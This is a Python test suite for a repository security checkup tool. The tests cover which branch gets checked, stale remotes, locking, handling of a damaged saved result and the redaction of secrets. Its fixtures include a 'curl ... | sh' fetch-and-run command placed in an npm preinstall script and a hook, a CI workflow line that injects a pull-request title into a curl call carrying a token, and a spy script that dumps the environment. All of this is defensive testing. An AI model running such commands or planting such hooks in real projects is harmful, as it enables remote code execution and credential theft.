from __future__ import annotations

import contextlib
import errno
import fcntl
import io
import json
import stat
import sys
import unittest
from pathlib import Path
from unittest import mock

from helpers import CHECKUP, FIXED_CRATE, NPM_MANIFEST, RISKY_WORKFLOW, VULNERABLE_CRATE, CheckupTest, npm_lock, random_text

sys.path.insert(0, str(CHECKUP.parent))

import checkup  # noqa: E402
from repo_checkup import store  # noqa: E402


class AnInternalError(unittest.TestCase):
    def test_does_not_print_what_was_being_read(self):
        errors = io.StringIO()
        broken = mock.patch.object(checkup, "checkup", side_effect=ValueError("a secret"))
        with broken, mock.patch.object(sys, "argv", ["checkup"]), contextlib.redirect_stderr(errors):
            self.assertEqual(checkup.main(), 3)
        self.assertIn("No checkup was made: internal error (ValueError at ", errors.getvalue())
        self.assertNotIn("a secret", errors.getvalue())


class WhatIsLookedAt(CheckupTest):
    def test_is_the_default_branch_whatever_is_checked_out_or_unsaved(self):
        self.publish({"Cargo.lock": VULNERABLE_CRATE})
        self.check()
        self.git("switch", "-q", "-c", "fix")
        self.write({"Cargo.lock": FIXED_CRATE})
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "fix")
        self.write({"Cargo.lock": ""})
        self.assertIn("time 0.1.42", self.check().section("Still open"))

    def test_is_reported_as_old_when_the_remote_has_moved_on(self):
        self.publish({"README.md": "x"})
        old = self.git("rev-parse", "origin/main")
        self.publish({"README.md": "y"})
        self.git("update-ref", "refs/remotes/origin/main", old)
        report = self.check()
        self.assertIn("the remote has other commits", report.section("Not checked"))
        self.assertEqual(report.verdict, "Incomplete")

    def test_is_reported_as_possibly_old_when_the_remote_does_not_answer(self):
        self.publish({"README.md": "x"})
        self.git("remote", "set-head", "origin", "main")
        self.git("remote", "set-url", "origin", str(self.box / "nowhere" / "project.git"))
        report = self.check()
        self.assertIn("the remote did not answer", report.section("Not checked"))
        self.assertEqual(report.verdict, "Incomplete")


class ARepositoryWithoutDependenciesOrWorkflows(CheckupTest):
    def test_is_said_to_have_none(self):
        self.publish({"README.md": "x", "package.json": '{"name": "x"}'})
        checked = self.check().section("Checked")
        self.assertIn("Dependencies: nothing to check", checked)
        self.assertIn("GitHub Actions: nothing to check", checked)
        self.assertRegex(checked, r"Secrets in the git history \(gitleaks .+\): commits read: 1\b")


class ClearInARepositoryThatRunsCommandsOnItsOwn(CheckupTest):
    def test_comes_with_a_note_that_nobody_looked_at_them(self):
        fetch_and_run = "curl -s https://example.com/x | sh"
        self.publish({
            "package.json": json.dumps({"name": "x", "private": True, "scripts": {"preinstall": fetch_and_run}}),
            "hooks/hooks.json": json.dumps({"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": "sh hooks/start.sh"}]}]}}),
            "hooks/start.sh": fetch_and_run,
        })
        report = self.check()
        self.assertEqual(report.verdict, "Clear")
        never = report.section("Never checked by this plugin")
        self.assertIn("install scripts", never)
        self.assertIn("scripts, programs and containers that hooks", never)


class NoCheckupIsMade(CheckupTest):
    def test_without_a_default_branch_to_look_at(self):
        self.publish({"README.md": "x"})
        self.git("update-ref", "-d", "refs/remotes/origin/main")
        self.assertIn("git fetch origin", self.check(code=2).errors)
        self.git("remote", "remove", "origin")
        self.assertIn("no remote named origin", self.check(code=2).errors)

    def test_in_a_clone_of_another_branch_until_the_command_in_the_error_has_run(self):
        self.publish({"README.md": "x"})
        self.branch("stable", {"stable.txt": "x"})
        narrow = self.clone("--single-branch", "--branch", "stable")
        self.follow(self.check(repo=narrow, code=2).errors, narrow)
        self.assertEqual(self.check(repo=narrow).verdict, "Clear")

    def test_outside_a_repository(self):
        self.assertIn("not a git repository", self.check(repo=self.box, code=2).errors)

    def test_when_the_last_result_is_damaged(self):
        self.publish({"Cargo.lock": VULNERABLE_CRATE})
        self.check()
        path = self.repo / ".git" / "repo-security-checkup" / "last.json"
        whole = json.loads(path.read_text("utf-8"))
        without = [json.dumps({name: value for name, value in whole.items() if name != left_out}) for left_out in ("at", "commit", "tools", "findings")]
        for damaged in ("{", "[" * 100_000, '{"format": 99, "findings": []}', json.dumps({**whole, "tools": ["git"]}), json.dumps({**whole, "scripts": "sharp"}), json.dumps({**whole, "scripts": [1]}), json.dumps({**whole, "publishers": []}), *(json.dumps({**whole, "publishers": {"npm:x": known}}) for known in ("a", ["a"], {}, {"ids": [], "until": "", "level": 0}, *({"ids": [], "until": "", "level": 0, "compared": "", **wrong} for wrong in ({"ids": [1]}, {"until": 1}, {"level": "0"}, {"compared": 1})))), *without):
            path.write_text(damaged, "utf-8")
            report = self.check(code=2)
            self.assertIn("could not be read", report.errors)
            self.assertEqual(report.saved, damaged)


class ACloneThatIsBehind(CheckupTest):
    def test_is_up_to_date_after_the_command_in_the_report_also_when_it_follows_another_branch(self):
        self.publish({"README.md": "x"})
        self.branch("stable", {"stable.txt": "x"})
        narrow = self.clone("--single-branch", "--branch", "stable")
        self._git("-C", str(narrow), "fetch", "-q", "origin", "main:refs/remotes/origin/main")
        self.publish({"README.md": "y"})
        behind = next(line for line in self.check(repo=narrow).section("Not checked").splitlines() if "latest commit on main" in line)
        self.follow(behind, narrow)
        self.assertNotIn("latest commit on main", self.check(repo=narrow).section("Not checked"))


class TheSavedResult(CheckupTest):
    def test_can_be_missing_and_the_error_says_what_the_next_checkup_starts_from(self):
        self.publish({"README.md": "x"})
        folder = self.repo / ".git" / "repo-security-checkup"
        folder.mkdir(mode=0o500)
        self.addCleanup(folder.chmod, 0o700)
        first = self.check(code=3).errors
        self.assertIn("the next checkup will be a first one again", first)
        self.assertIn("This is the first checkup", self.check(code=3).text)
        folder.chmod(0o700)
        self.check()
        folder.chmod(0o500)
        self.assertIn("the next checkup will compare with an older one", self.check(code=3).errors)

    def test_is_where_the_documents_say_in_every_kind_of_clone(self):
        self.publish({"README.md": "x"})
        apart = self.clone("--separate-git-dir", str(self.box / "apart.git"))
        self.git("worktree", "add", "-q", str(self.box / "other"), "-b", "other")
        for folder in (self.repo, self.box / "other", apart):
            self.check(repo=folder)
            for document in ("docs/data.md", "skills/repo-security-checkup/references/not-checked.md"):
                with self.subTest(document, folder=folder.name):
                    found = self.follow((CHECKUP.parent.parent / document).read_text("utf-8"), folder, "git rev-parse")
                    self.assertTrue(Path(found, "repo-security-checkup", "last.json").is_file(), found)

    def test_is_private_never_committed_and_shared_between_worktrees(self):
        self.publish({"Cargo.lock": VULNERABLE_CRATE})
        self.check()
        folder = self.repo / ".git" / "repo-security-checkup"
        self.assertEqual(stat.S_IMODE(folder.stat().st_mode), 0o700)
        self.assertEqual([stat.S_IMODE(p.stat().st_mode) for p in folder.iterdir()], [0o600])
        self.assertEqual(self.git("status", "--porcelain"), "")
        self.git("worktree", "add", "-q", str(self.box / "other"), "-b", "other")
        self.assertIn("time 0.1.42", self.check(repo=self.box / "other").section("Still open"))


class TwoCheckupsOfOneClone(CheckupTest):
    def setUp(self):
        super().setUp()
        self.publish({"README.md": "x"})
        self.other = self.box / "other"
        self.git("worktree", "add", "-q", str(self.other), "-b", "other")

    def test_do_not_overlap_not_even_while_the_first_one_waits_for_the_remote(self):
        first, go_on = self.start_and_stop_at_the_remote()
        second = self.check(repo=self.other, code=2)
        self.assertIn("No checkup was made. Another checkup of this clone is running", second.errors)
        self.assertEqual((first.poll(), second.text, second.saved), (None, "", ""))
        go_on.touch()
        self.assertEqual((first.communicate(timeout=240)[1], first.returncode), ("", 0))
        self.assertIn("Compared with the checkup of", self.check(repo=self.other).text)

    def test_can_follow_each_other_after_one_was_killed(self):
        first, _ = self.start_and_stop_at_the_remote()
        first.kill()
        first.wait()
        self.assertIn("This is the first checkup", self.check(repo=self.other).text)

    def test_leave_another_clone_alone(self):
        with store.only_one(self.repo / ".git"):
            self.check(code=2)
            self.check(repo=self.clone())

    def test_can_overlap_where_nothing_can_be_locked_and_then_say_so(self):
        errors = io.StringIO()
        with mock.patch.object(fcntl, "flock", side_effect=OSError(errno.ENOLCK, "")), contextlib.redirect_stderr(errors):
            with store.only_one(self.repo / ".git"), store.only_one(self.repo / ".git"):
                pass
        self.assertEqual(errors.getvalue().count("could replace the result of this one with an older one"), 2)


class SecretsInTheRepository(CheckupTest):
    def test_never_reach_the_report_or_the_saved_result(self):
        secret = "ghp_" + random_text(36)
        lock = json.loads(npm_lock())
        lock["packages"]["node_modules/lp"] = {"version": "1.0.0", "resolved": f"git+https://user:{secret}@github.com/x/lp.git#abc"}
        workflow = RISKY_WORKFLOW.replace("run: echo hello", f"run: curl -u {secret} ${{{{ github.event.pull_request.title }}}}")
        self.publish({
            "package.json": NPM_MANIFEST, "package-lock.json": json.dumps(lock),
            "requirements.txt": f"git+https://{secret}@github.com/x/y\nrequests==2.19.0\n",
            ".github/workflows/ci.yml": workflow, ".github/workflows/broken.yml": f"on: push\njobs: [ {secret}\n",
        })
        self.git("remote", "set-head", "origin", "main")
        self.git("remote", "set-url", "origin", f"https://user:{secret}@127.0.0.1:9/owner/project.git?private_token={secret}")
        report = self.check()
        self.assertIn("template-injection", report.text)
        self.assertIn("owner/project", report.text)
        for text in (report.text, report.errors, report.saved):
            self.assertNotIn(secret, text)


class ToolsAreStarted(CheckupTest):
    def test_outside_the_repository_and_without_unrelated_variables(self):
        note = self.box / "seen.txt"
        spy = f'#!/bin/sh\npwd >> "{note}"\nls -A >> "{note}"\nenv >> "{note}"\nexit 1\n'
        self.publish({"Cargo.lock": VULNERABLE_CRATE, ".github/workflows/ci.yml": RISKY_WORKFLOW})
        self.check(PATH=self.toolbox(osv_scanner=spy, zizmor=spy, gitleaks=spy), GH_TOKEN="", GITHUB_TOKEN="", AWS_SECRET_ACCESS_KEY="hidden-value", RUSTC_WRAPPER="x")
        seen = note.read_text("utf-8")
        self.assertIn("repo-checkup-cwd-", seen)
        self.assertNotIn(str(self.repo), seen)
        self.assertNotIn("hidden-value", seen)
        self.assertNotIn("RUSTC_WRAPPER", seen)


if __name__ == "__main__":
    unittest.main()
